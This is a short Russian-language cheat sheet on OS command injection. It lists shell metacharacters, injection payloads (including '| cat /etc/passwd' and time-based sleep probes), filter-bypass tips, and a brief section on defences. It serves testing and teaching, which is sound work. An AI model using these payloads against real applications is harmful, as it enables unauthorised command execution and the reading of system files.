# OS Command Injection — Шпаргалка

## Обнаружение

Вставляй shell-метасимволы и смотри поведение или задержки.

```
;
|
||
&
&&
`
$( )
%0a                  # newline
```

## Payload'ы

### Базовые
```
; id
| id
|| id
& id
&& id
`id`
$(id)
```

### Time-based (blind)
```
; sleep 5
| sleep 5
& ping -c 5 127.0.0.1
```

### Перенаправление вывода (если можно читать файлы)
```
; id > /var/www/static/out.txt
| cat /etc/passwd
```

### Полезные команды
```
id
whoami
uname -a
cat /etc/passwd
ls -la
```

## Советы

- Разные оболочки (sh, bash, cmd.exe, PowerShell) — разный синтаксис
- Пробуй и Unix-, и Windows-разделители
- Blind → задержки по времени или out-of-band (DNS, HTTP callback)
- Если пробелы фильтруются: `%20`, `${IFS}`

## Защита

- Не вызывать OS-команды с пользовательским вводом
- Если без этого никак: строгий allowlist, без shell-метасимволов
- Использовать API языка вместо shell (`subprocess` со списком аргументов, не `shell=True`)
- Минимальные привилегии у процесса приложения
